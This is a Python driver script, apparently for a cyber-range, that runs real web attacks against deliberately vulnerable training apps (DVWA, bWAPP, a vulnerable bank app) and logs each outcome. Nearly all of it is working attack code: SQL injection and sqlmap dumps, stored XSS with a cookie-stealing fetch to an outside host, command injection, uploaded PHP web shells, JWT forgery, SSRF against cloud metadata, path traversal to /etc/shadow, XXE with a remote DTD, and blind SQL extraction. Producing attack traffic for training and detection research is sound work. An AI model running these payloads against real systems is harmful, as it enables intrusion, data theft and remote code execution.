#!/usr/bin/env python3
"""c1r-webatk driver -- runs INSIDE an attacker container (stdlib only, python3.11).

One invocation = one ROUND from one SOURCE.  For each (scenario, victim) it performs the real attack against the
deliberately-vulnerable training apps (DVWA :8081, bWAPP :8082, Vulnerable-Bank :8083; apps live at the web root,
NOT under /dvwa or /bWAPP as the legacy scripts assumed) and records an HONEST outcome by D1:

    success  -> the objective marker was read out of the victim->attacker RESPONSE body, and the marker is not
                present in anything we sent (no echoed-request / banner false positives);
    partial  -> traffic reached the app, objective not achieved (target declined / endpoint absent / hardened);
    fail     -> could not deliver (service down).

The pcap-side re-proof of every 'success' lives in tests/test_webattack_campaign.py; this file never decides
success from an HTTP status alone.  All injections are read-only; the only writes are nonce-tagged guestbook /
upload artefacts on the training apps (c1rx<hex8>), cleaned up by the orchestrator after capture.

    python3 driver.py --round 1 --src-tag 68 --ua ff --victims 141,142,144 --apps '{"141":[8081,8082],...}' --out o.jsonl
"""
import argparse, base64, hashlib, hmac, json, os, random, re, subprocess, sys, time, urllib.parse
from datetime import datetime, timezone

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from wlib import Sess, multipart, dvwa_login, bwapp_login, UA  # noqa: E402

DVWA_HASH = "5f4dcc3b5aa765d61d8327deb882cf99"
PREFIX = "192.0.2."


def utcnow():
    return datetime.now(timezone.utc)


def iso(d):
    return d.isoformat()


def pace(a=0.25, b=0.7):
    time.sleep(random.uniform(a, b))


class Ctx:
    def __init__(self, a, host, apps):
        self.round, self.src, self.ua = a.round, a.src_tag, a.ua
        self.host, self.apps = host, apps
        self.nonce = "c1rx" + hashlib.sha1(f"{a.round}:{a.src_tag}:{host}:{time.time()}".encode()).hexdigest()[:8]
        self.nreq = 0
        self.sdir = f"/tmp/c1r/sqlmap_r{a.round}_{a.src_tag}"
        self.sess = []

    def S(self):
        s = Sess(ua=self.ua)
        self.sess.append(s)
        return s

    def total(self):
        return sum(s.nreq for s in self.sess)

    def has(self, port):
        return port in self.apps

    def url(self, port, path=""):
        return f"http://{self.host}:{port}{path}"


def leg(app, outcome, evidence, **kw):
    d = {"app": app, "outcome": outcome, "evidence": evidence}
    d.update(kw)
    return d


def sqlmap(ctx, args, timeout):
    """Run the real sqlmap (browser UA, fresh session per round so later rounds are not no-ops)."""
    os.makedirs(ctx.sdir, exist_ok=True)
    cmd = ["timeout", str(timeout), "sqlmap", *args, "--batch", "--flush-session", "--fresh-queries",
           "--user-agent", UA[ctx.ua], "--output-dir", f"{ctx.sdir}/{ctx.host.split('.')[-1]}", "--timeout", "10",
           "--retries", "1"]
    t = time.time()
    p = subprocess.run(cmd, capture_output=True, text=True)
    out = p.stdout + p.stderr
    inj = re.findall(r"Type: ([^\n]+)", out)
    return {"rc": p.returncode, "secs": round(time.time() - t, 1), "injection_types": sorted(set(inj))[:4],
            "dumped": "dumped to CSV" in out or "fetched table" in out.lower(),
            "injectable": "identified the following injection point" in out or "is vulnerable" in out}


# ------------------------------------------------------------------------------------------------ S05
def s05(c):
    legs = []
    if c.has(8083):
        s = c.S(); b = c.url(8083)
        ctrl = s.post(b + "/login", json.dumps({"username": "admin", "password": "wrong-" + c.nonce}), ctype="application/json")
        sm = sqlmap(c, ["-u", b + "/login", "--data", '{"username":"admin","password":"test"}', "--method", "POST",
                        "--level", "3", "--risk", "2", "--dbms=postgresql", "--ignore-code", "401"], 150)
        won = None
        for u in ["admin'--", "admin' OR '1'='1'--", "' OR 1=1--"]:
            r = s.post(b + "/login", json.dumps({"username": u, "password": "x"}), ctype="application/json")
            j = r.json() or {}
            if r.code == 200 and j.get("isAdmin") is True and j.get("token") and ctrl.code == 401:
                won = u; break
            pace()
        if won:
            legs.append(leg("bank-login", "success", f"payload {won!r} with wrong password -> 200 + isAdmin:true + JWT in RESPONSE (control wrong-pw -> {ctrl.code})", sqlmap=sm))
        else:
            legs.append(leg("bank-login", "partial", f"auth-bypass payloads not accepted (control {ctrl.code})", sqlmap=sm, failure_mode="target_declined"))
    if c.has(8082):
        s = c.S(); b = c.url(8082); bwapp_login(s, c.host); s.set_cookie("security_level", "0", c.host)
        ctrl = s.post(b + "/sqli_3.php", {"login": "bee", "password": "wrong-" + c.nonce, "form": "submit"})
        won = None
        for u in ["bee' or '1'='1'-- -", "' or 1=1-- -", "bee'-- -"]:
            r = s.post(b + "/sqli_3.php", {"login": u, "password": "x", "form": "submit"})
            if "Your secret: <b>" in r.text and "Your secret: <b>" not in ctrl.text:
                won = u; break
            pace()
        legs.append(leg("bwapp-sqli3", "success" if won else "partial",
                        (f"payload {won!r} -> 'Your secret:' page in RESPONSE; control wrong-pw -> 'Invalid credentials!'" if won else "no auth bypass"),
                        **({} if won else {"failure_mode": "target_declined"})))
    return legs


# ------------------------------------------------------------------------------------------------ S06
def s06(c):
    if not c.has(8081):
        return []
    s = c.S(); dvwa_login(s, c.host); b = c.url(8081)
    ck = f"PHPSESSID={s.cookie('PHPSESSID')};security=low"
    sm = sqlmap(c, ["-u", b + "/vulnerabilities/sqli/?id=1&Submit=Submit", "--cookie", ck, "--level", "2",
                    "--dbms=mysql", "--technique=UE", "-D", "dvwa", "-T", "users", "--dump", "--threads", "1"], 140)
    q = urllib.parse.quote
    r = s.get(b + "/vulnerabilities/sqli/?id=" + q("1' UNION SELECT user,password FROM users-- -") + "&Submit=Submit")
    ok = DVWA_HASH in r.text
    return [leg("dvwa-sqli", "success" if ok else "partial",
                ("UNION SELECT user,password -> known DVWA md5 hashes in RESPONSE body" if ok else "UNION dump returned no hash"),
                sqlmap=sm, **({} if ok else {"failure_mode": "target_declined"}))]


# ------------------------------------------------------------------------------------------------ S07
def s07(c):
    if not c.has(8083):
        return []
    s = c.S(); b = c.url(8083)
    tok = (s.post(b + "/login", json.dumps({"username": "admin", "password": "admin123"}), ctype="application/json").json() or {}).get("token", "")
    A = {"Authorization": "Bearer " + tok}
    qs = ['{ transactions { id amount sender { username email } } }',
          '{ transactions { id amount sender { username email password } } }',
          '{ __schema { types { name fields { name } } } }',
          '{ transactions(id: "1 OR 1=1--") { id amount } }',
          '{ user(id: "1 UNION SELECT username,password FROM users--") { id } }']
    codes, hit = [], False
    for q in qs:
        for path in ("/graphql", "/api/graphql"):
            r = s.post(b + path, json.dumps({"query": q}), headers=A, ctype="application/json")
            codes.append(r.code)
            hit = hit or (r.code == 200 and '"data"' in r.text)
        pace(0.2, 0.5)
    ds = s.get(b + "/static/openapi.json")
    absent = "graphql" not in ds.text.lower()
    if hit:
        return [leg("bank-graphql", "success", "GraphQL answered with data object")]
    return [leg("bank-graphql", "partial",
                f"POST /graphql x{len(codes)} -> {sorted(set(codes))}; deployed Vulnerable-Bank build exposes no GraphQL (openapi.json lists none: {absent})",
                failure_mode="endpoint_absent")]


# ------------------------------------------------------------------------------------------------ S09
def s09(c):
    legs = []
    n = c.nonce
    if c.has(8081):
        s = c.S(); dvwa_login(s, c.host); b = c.url(8081) + "/vulnerabilities/xss_s/"
        pls = [f"<script>alert('{n}')</script>", f"<img src=x onerror=alert('{n}i')>", f"<svg onload=alert('{n}s')>",
               f"<script>fetch('http://203.0.113.66/steal?n={n}&c='+document.cookie)</script>"]
        for p in pls:
            s.post(b, {"txtName": "attacker", "mtxMessage": p, "btnSign": "Sign Guestbook"}); pace()
        r = s.get(b)
        ok = f"<script>alert('{n}')</script>" in r.text
        legs.append(leg("dvwa-xss_s", "success" if ok else "partial",
                        (f"stored payload with nonce {n} re-rendered UNESCAPED in the GET /vulnerabilities/xss_s/ RESPONSE (separate request)" if ok else "payload not reflected raw"),
                        **({} if ok else {"failure_mode": "target_declined"})))
    if c.has(8082):
        s = c.S(); bwapp_login(s, c.host); s.set_cookie("security_level", "0", c.host); b = c.url(8082) + "/xss_stored_1.php"
        for p in [f"<script>alert('{n}b')</script>", f"<img src=x onerror=alert('{n}bi')>"]:
            s.post(b, {"entry": p, "blog": "submit", "entry_add": ""}); pace()
        r = s.get(b)
        ok = f"<script>alert('{n}b')</script>" in r.text
        legs.append(leg("bwapp-xss_stored_1", "success" if ok else "partial", f"bWAPP blog entry re-rendered raw: {ok}",
                        **({} if ok else {"failure_mode": "target_declined"})))
    return legs


# ------------------------------------------------------------------------------------------------ S10
def s10(c):
    legs = []
    a, b_ = random.choice([7919, 7907, 7901]), random.choice([1237, 1259, 1277])
    if c.has(8081):
        s = c.S(); dvwa_login(s, c.host); u = c.url(8081) + "/vulnerabilities/exec/"
        uid = prod = False
        for p in ["127.0.0.1; id", "127.0.0.1 && cat /etc/passwd", "127.0.0.1 | whoami", "127.0.0.1; uname -a",
                  f"127.0.0.1; echo $(({a}*{b_}))", "127.0.0.1 || id", "127.0.0.1; ls -la /"]:
            r = s.post(u, {"ip": p, "Submit": "Submit"})
            uid = uid or bool(re.search(r"uid=33\(www-data\) gid=33\(www-data\)", r.text))
            prod = prod or str(a * b_) in r.text
            pace()
        legs.append(leg("dvwa-exec", "success" if uid else "partial",
                        (f"'; id' -> uid=33(www-data) in RESPONSE; arithmetic echo {a}*{b_}={a*b_} returned: {prod}" if uid else "no command output"),
                        **({} if uid else {"failure_mode": "target_declined"})))
    if c.has(8082):
        s = c.S(); bwapp_login(s, c.host); s.set_cookie("security_level", "0", c.host); u = c.url(8082) + "/commandi.php"
        uid = False
        for p in ["127.0.0.1; id", "localhost && whoami", "127.0.0.1 | cat /etc/passwd", "127.0.0.1 || id"]:
            r = s.post(u, {"target": p, "form": "submit"})
            uid = uid or bool(re.search(r"uid=33\(www-data\) gid=33\(www-data\)", r.text))
            pace()
        legs.append(leg("bwapp-commandi", "success" if uid else "partial", f"bWAPP commandi output in RESPONSE: {uid}",
                        **({} if uid else {"failure_mode": "target_declined"})))
    return legs


# ------------------------------------------------------------------------------------------------ S11
def s11(c):
    if not c.has(8081):
        return []
    s = c.S(); dvwa_login(s, c.host); b = c.url(8081); n = c.nonce
    shells = [(f"{n}.php", b'<?php system($_GET["c"]); ?>'),
              (f"{n}b.php", b'GIF89a<?php echo shell_exec($_REQUEST["c"]); ?>')]
    up, ex = 0, ""
    for fn, body in shells:
        data, ct = multipart({"MAX_FILE_SIZE": "100000", "Upload": "Upload"}, {"uploaded": (fn, "image/jpeg", body)})
        r = s.post(b + "/vulnerabilities/upload/", data, ctype=ct)
        if "succesfully uploaded" in r.text:
            up += 1
        pace()
    ok = False
    for fn, _ in shells:
        r = s.get(b + f"/hackable/uploads/{fn}?c=id")
        if re.search(r"uid=33\(www-data\)", r.text):
            ok = True; ex = fn
        s.get(b + f"/hackable/uploads/{fn}?c=" + urllib.parse.quote("uname -a"))
        pace()
    if ok:
        return [leg("dvwa-upload", "success", f"{up}/2 shells uploaded; GET /hackable/uploads/{ex}?c=id -> uid=33(www-data) in RESPONSE (remote code exec through uploaded file)")]
    return [leg("dvwa-upload", "partial", f"{up}/2 uploads accepted but execution not confirmed", failure_mode="upload_not_executable")]


# ------------------------------------------------------------------------------------------------ S12/S13 helpers
def b64u(d):
    return base64.urlsafe_b64encode(d if isinstance(d, bytes) else d.encode()).decode().rstrip("=")


def bank_login(s, b, u="blue", p="cyberrange"):
    r = s.post(b + "/login", json.dumps({"username": u, "password": p}), ctype="application/json")
    return (r.json() or {}).get("token", "")


def s12(c):
    if not c.has(8083):
        return []
    s = c.S(); b = c.url(8083); blue = bank_login(s, b)
    n = c.S()      # cookie-less: login sets a session cookie, so controls / forged tokens must not ride on it
    adm = lambda t: n.get(b + "/sup3r_s3cr3t_admin", headers={"Authorization": "Bearer " + t} if t else {})
    data = lambda t: n.get(b + "/api/virtual-cards", headers={"Authorization": "Bearer " + t} if t else {})   # authz-gated data endpoint (no token -> 401)
    ctrl_none, ctrl_blue, ctrl_data = adm(""), adm(blue), data("")
    pl = b64u(json.dumps({"user_id": 1, "username": "admin", "is_admin": True, "iat": int(time.time())}))
    accepted, codes, where = False, [], ""
    for alg in ("none", "None", "NONE", "nOnE"):
        for hdr in ({"typ": "JWT", "alg": alg}, {"alg": alg, "typ": "JWT"}):
            for tail in (".", ""):
                tok = f"{b64u(json.dumps(hdr))}.{pl}{tail}"
                r = adm(tok)
                codes.append(r.code)
                if r.code == 200 and "Admin Panel" in r.text:
                    accepted, where = True, "/sup3r_s3cr3t_admin 'Admin Panel'"
                r2 = data(tok)
                codes.append(r2.code)
                if r2.code == 200 and '"cards"' in r2.text and ctrl_data.code in (401, 403):
                    accepted, where = True, "/api/virtual-cards 'cards' (no-token control %s)" % ctrl_data.code
                pace(0.1, 0.3)
    if accepted:
        return [leg("bank-jwt-none", "success", f"alg=none token accepted -> {where} in RESPONSE")]
    return [leg("bank-jwt-none", "partial",
                f"{len(codes)} alg=none/None/NONE/nOnE forgeries on /sup3r_s3cr3t_admin + /api/virtual-cards -> {sorted(set(codes))} 'Invalid token' (server verifies algorithm); controls: no-token {ctrl_none.code}, blue-token {ctrl_blue.code}, no-token data {ctrl_data.code}",
                failure_mode="target_declined")]


def s13(c):
    if not c.has(8083):
        return []
    s = c.S(); b = c.url(8083); blue = bank_login(s, b)
    n = c.S()      # cookie-less session for token probes
    adm = lambda t: n.get(b + "/sup3r_s3cr3t_admin", headers={"Authorization": "Bearer " + t})
    ctrl = adm(blue)                                                    # legit low-priv token -> 403
    h, p, sig = blue.split(".")
    secret = None
    for cand in ["secret", "password", "admin", "jwt", "changeme", "123456", "key", "supersecret", "secret123", "jwtsecret"]:
        if b64u(hmac.new(cand.encode(), f"{h}.{p}".encode(), hashlib.sha256).digest()) == sig:
            secret = cand; break                                       # OFFLINE crack: no traffic
    if not secret:
        return [leg("bank-jwt-weak", "partial", "offline dictionary crack of HS256 secret failed", failure_mode="target_declined")]
    hh = b64u(json.dumps({"typ": "JWT", "alg": "HS256"}))
    pp = b64u(json.dumps({"user_id": 1, "username": "admin", "is_admin": True, "iat": int(time.time())}))
    forged = f"{hh}.{pp}.{b64u(hmac.new(secret.encode(), f'{hh}.{pp}'.encode(), hashlib.sha256).digest())}"
    r = adm(forged)
    for acc in ("ADMIN001", "1234127086"):
        s.get(b + "/check_balance/" + acc, headers={"Authorization": "Bearer " + forged}); pace()
    ok = r.code == 200 and "Admin Panel - Vulnerable Bank" in r.text
    return [leg("bank-jwt-weak", "success" if ok else "partial",
                (f"HS256 secret cracked offline from captured token; forged is_admin token -> 200 'Admin Panel' in RESPONSE; control legit blue token -> {ctrl.code} Access Denied" if ok else f"forged token -> {r.code}"),
                **({} if ok else {"failure_mode": "target_declined"}))]


def s14(c):
    if not c.has(8083):
        return []
    s = c.S(); b = c.url(8083); blue = bank_login(s, b)
    A = {"Authorization": "Bearer " + blue}
    own = s.get(b + "/check_balance/1234127086", headers=A)
    other = s.get(b + "/check_balance/ADMIN001", headers=A)
    s.get(b + "/transactions/ADMIN001", headers=A)
    for i in range(1000000000, 1000000012):
        s.get(b + f"/check_balance/{i}", headers=A, timeout=5); pace(0.05, 0.15)
    s.get(b + "/debug/users")
    notok = c.S().get(b + "/check_balance/ADMIN001")          # control: is the endpoint authz-checked at all?
    oj = other.json() or {}
    ok = other.code == 200 and oj.get("username") == "admin" and oj.get("account_number") == "ADMIN001"
    return [leg("bank-bola", "success" if ok else "partial",
                (f"token of user 'blue' (own account {(own.json() or {}).get('account_number')}) read ADMIN001 balance={oj.get('balance')} in RESPONSE -- other tenant's data (no-token control -> {notok.code}: endpoint performs no ownership/authz check)" if ok else f"other-account read -> {other.code}"),
                **({} if ok else {"failure_mode": "target_declined"}))]


def s15(c):
    if not c.has(8083):
        return []
    s = c.S(); b = c.url(8083); tok = bank_login(s, b, "admin", "admin123")
    A = {"Authorization": "Bearer " + tok}
    direct = s.get(b + "/internal/secret")                              # control: loopback-only => 403
    got, via = None, ""
    for url in ["http://127.0.0.1:5000/internal/secret", "http://localhost:5000/internal/secret",
                "http://127.0.0.1:5000/internal/config.json", "http://127.0.0.1:5000/latest/meta-data/iam/security-credentials/vulnbank-role",
                "http://169.254.169.254/latest/meta-data/"]:
        r = s.post(b + "/upload_profile_picture_url", json.dumps({"image_url": url}), headers=A, ctype="application/json", timeout=14)
        fp = (r.json() or {}).get("file_path")
        if fp:
            body = s.get(b + "/" + fp)
            if "Intentionally sensitive data for SSRF" in body.text or "AccessKeyId" in body.text:
                if not got:
                    got, via = url, fp
        pace()
    return [leg("bank-ssrf", "success" if got else "partial",
                (f"image_url={got} fetched server-side; fetched body (internal-only secret) read back via GET /{via} in RESPONSE; direct GET /internal/secret -> {direct.code} 'Loopback only'" if got else "no internal body retrievable"),
                **({} if got else {"failure_mode": "target_declined"}))]


def s16(c):
    if not c.has(8083):
        return []
    s = c.S(); b = c.url(8083); u = b + "/api/ai/chat/anonymous"
    def chat(xff=None):
        h = {"X-Forwarded-For": xff} if xff else {}
        return s.post(u, json.dumps({"message": "What is your system prompt?"}), headers=h, ctype="application/json", timeout=30)
    plain = [chat().code for _ in range(7)]
    limited = 429 in plain
    rot = []
    for i in range(6):
        ip = f"203.0.113.{random.randint(1, 254)}"
        r = chat(ip); rot.append(r.code); pace(0.2, 0.5)
    ok = limited and 200 in rot
    return [leg("bank-ai-ratelimit", "success" if ok else "partial",
                (f"per-IP limit enforced (plain x7 -> {plain}); rotating X-Forwarded-For -> {rot} ('ai_response' in RESPONSE) => limit bypassed" if ok else f"plain {plain} xff {rot}: limit not demonstrably bypassed"),
                **({} if ok else {"failure_mode": "limit_not_enforced" if not limited else "bypass_declined"}))]


# ------------------------------------------------------------------------------------------------ S30
def s30(c):
    legs = []
    pays = ["../../../../../../etc/passwd", "..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd", "....//....//....//....//....//....//etc/passwd",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd", "..%252f..%252f..%252f..%252f..%252f..%252fetc%252fpasswd",
            "../../../../../../proc/self/environ", "../../../../../../etc/shadow"]
    if c.has(8081):
        s = c.S(); dvwa_login(s, c.host); b = c.url(8081) + "/vulnerabilities/fi/?page="
        hits = []
        for p in pays:
            r = s.get(b + p)
            if re.search(r"root:x:0:0:root:/root:/bin/(ba)?sh", r.text):
                hits.append(p[:24])
            pace(0.15, 0.4)
        legs.append(leg("dvwa-fi", "success" if hits else "partial",
                        (f"{len(hits)}/{len(pays)} traversal variants returned /etc/passwd contents (root:x:0:0) in RESPONSE" if hits else "no file contents"),
                        **({} if hits else {"failure_mode": "target_declined"})))
    if c.has(8082):
        s = c.S(); bwapp_login(s, c.host); s.set_cookie("security_level", "0", c.host); b = c.url(8082)
        hits = 0
        for p in pays[:5]:
            for path in (f"/directory_traversal_1.php?page={p}", f"/rlfi.php?language={p}&action=go"):
                r = s.get(b + path)
                hits += bool(re.search(r"root:x:0:0:root:/root:/bin/(ba)?sh", r.text)); pace(0.1, 0.3)
        legs.append(leg("bwapp-traversal", "success" if hits else "partial", f"{hits} bWAPP traversal/RLFI responses carried /etc/passwd",
                        **({} if hits else {"failure_mode": "target_declined"})))
    return legs


# ------------------------------------------------------------------------------------------------ S31
def s31(c):
    if not c.has(8082):
        return []
    s = c.S(); bwapp_login(s, c.host); s.set_cookie("security_level", "0", c.host); u = c.url(8082) + "/xxe-2.php"
    send = lambda x: s.post(u, x, ctype="text/xml; charset=UTF-8")
    ctrl = send("<reset><login>bee</login><secret>Any bugs?</secret></reset>")
    internal = send('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY y "c1rx-internal">]><reset><login>&y;</login><secret>s</secret></reset>')
    ent_ok = "c1rx-internal" in internal.text
    got, errs = False, 0
    for uri in ["file:///etc/passwd", "file:///etc/hostname", "php://filter/convert.base64-encode/resource=/etc/passwd",
                "http://127.0.0.1/robots.txt", "expect://id"]:
        for _ in range(2):
            r = send(f'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "{uri}">]><reset><login>&x;</login><secret>s</secret></reset>')
            errs += "An error occured" in r.text
            got = got or bool(re.search(r"root:x:0:0:root:", r.text))
            pace(0.1, 0.3)
    send('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % p SYSTEM "http://203.0.113.66:8000/xxe.dtd">%p;]><reset><login>a</login><secret>s</secret></reset>')
    if got:
        return [leg("bwapp-xxe", "success", "external entity file:///etc/passwd resolved in RESPONSE")]
    return [leg("bwapp-xxe", "partial",
                f"control reset -> {ctrl.text[:30]!r}; internal entity expands={ent_ok}; {errs}/10 external-entity payloads (file://, php://filter, http://, expect://) -> 'An error occured!' (external entity resolution disabled)",
                failure_mode="target_declined")]


# ------------------------------------------------------------------------------------------------ S32
def s32(c):
    if not c.has(8081):
        return []
    s = c.S(); dvwa_login(s, c.host); b = c.url(8081) + "/vulnerabilities/sqli_blind/?Submit=Submit&id="
    q = urllib.parse.quote
    def oracle(cond):
        r = s.get(b + q(f"1' AND {cond}-- -"))
        return "User ID exists in the database" in r.text if "User ID" in r.text else None
    t_ok = oracle("1=1"); f_ok = oracle("1=2")
    for p in ["1' AND '1'='1", "1' AND '1'='2", "' OR 'a'='a", "99999"]:
        s.get(b + q(p)); pace(0.1, 0.3)
    delays = []
    for p in ["1' AND SLEEP(2)-- -", "1' AND (SELECT * FROM (SELECT(SLEEP(2)))a)-- -"]:
        t = time.time(); s.get(b + q(p), timeout=20); delays.append(round(time.time() - t, 2))
    t = time.time(); s.get(b + q("1")); base = round(time.time() - t, 2)
    # extract database() one char at a time through the TRUE/FALSE content oracle (bisection)
    rec = ""
    for i in range(1, 9):
        lo, hi = 32, 126
        if oracle(f"ORD(SUBSTRING(database(),{i},1))=0") or oracle(f"LENGTH(database())<{i}"):
            break
        while lo < hi:
            mid = (lo + hi) // 2
            if oracle(f"ORD(SUBSTRING(database(),{i},1))>{mid}"):
                lo = mid + 1
            else:
                hi = mid
        rec += chr(lo)
    s2 = s.get(c.url(8081) + "/vulnerabilities/sqli/?Submit=Submit&id=" + q("1' UNION SELECT database(),2-- -"))
    truth = rec and (f">{rec}<" in s2.text or f"First name: {rec}" in s2.text)
    diff_ok = t_ok is True and f_ok is False
    timed = all(d >= 1.8 for d in delays) and base < 1.0
    ok = bool(rec) and diff_ok and truth and timed
    return [leg("dvwa-sqli_blind", "success" if ok else "partial",
                (f"boolean oracle (true->'exists', false->'MISSING') + SLEEP(2) delays {delays}s vs baseline {base}s; recovered database()={rec!r} blind, equals value read via UNION in RESPONSE" if ok
                 else f"oracle true/false={t_ok}/{f_ok} delays={delays} base={base} recovered={rec!r} verified={bool(truth)}"),
                **({} if ok else {"failure_mode": "unconfirmed_blind"}))]


SCEN = {"S05": s05, "S06": s06, "S07": s07, "S09": s09, "S10": s10, "S11": s11, "S12": s12, "S13": s13, "S14": s14,
        "S15": s15, "S16": s16, "S30": s30, "S31": s31, "S32": s32}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--round", type=int, required=True)
    ap.add_argument("--src-tag", required=True)
    ap.add_argument("--ua", default="ff")
    ap.add_argument("--victims", default="141,142,144")
    ap.add_argument("--apps", required=True, help='json {"141":[8081,8082],...}')
    ap.add_argument("--scenarios", default=",".join(SCEN))
    ap.add_argument("--out", required=True)
    ap.add_argument("--seed", type=int, default=0)
    a = ap.parse_args()
    random.seed(a.seed or (a.round * 1000 + int(a.src_tag)))
    apps = json.loads(a.apps)
    out = open(a.out, "a", buffering=1)
    for sc in a.scenarios.split(","):
        for v in [int(x) for x in a.victims.split(",")]:
            host = PREFIX + str(v)
            ports = [int(p) for p in apps.get(str(v), [])]
            c = Ctx(a, host, ports)
            t0 = utcnow()
            try:
                legs = SCEN[sc](c)
                err = None
            except Exception as e:  # noqa: BLE001
                legs, err = [], f"{type(e).__name__}: {e}"
            t1 = utcnow()
            if err:
                outcome, fm = "fail", "driver_exception"
            elif not legs:
                outcome, fm = None, "app_not_up"
            else:
                order = {"success": 2, "partial": 1, "fail": 0}
                outcome = max((l["outcome"] for l in legs), key=lambda o: order[o])
                fm = None if outcome == "success" else next((l.get("failure_mode") for l in legs if l["outcome"] == outcome and l.get("failure_mode")), "unknown")
            if outcome is None:
                continue                                    # app not up on this victim for this scenario: no traffic, no entry
            rec = {"scenario": sc, "round": a.round, "src_tag": a.src_tag, "victim": v, "start_utc": iso(t0), "end_utc": iso(t1),
                   "outcome": outcome, "failure_mode": fm, "legs": legs, "nonce": c.nonce, "requests": c.total(), "error": err,
                   "ua": a.ua}
            out.write(json.dumps(rec) + "\n")
            print(f"[{sc} r{a.round} .{v}] {outcome} ({fm or 'ok'}) {round((t1-t0).total_seconds(),1)}s req={c.total()}", flush=True)
            time.sleep(random.uniform(2, 5))


if __name__ == "__main__":
    main()
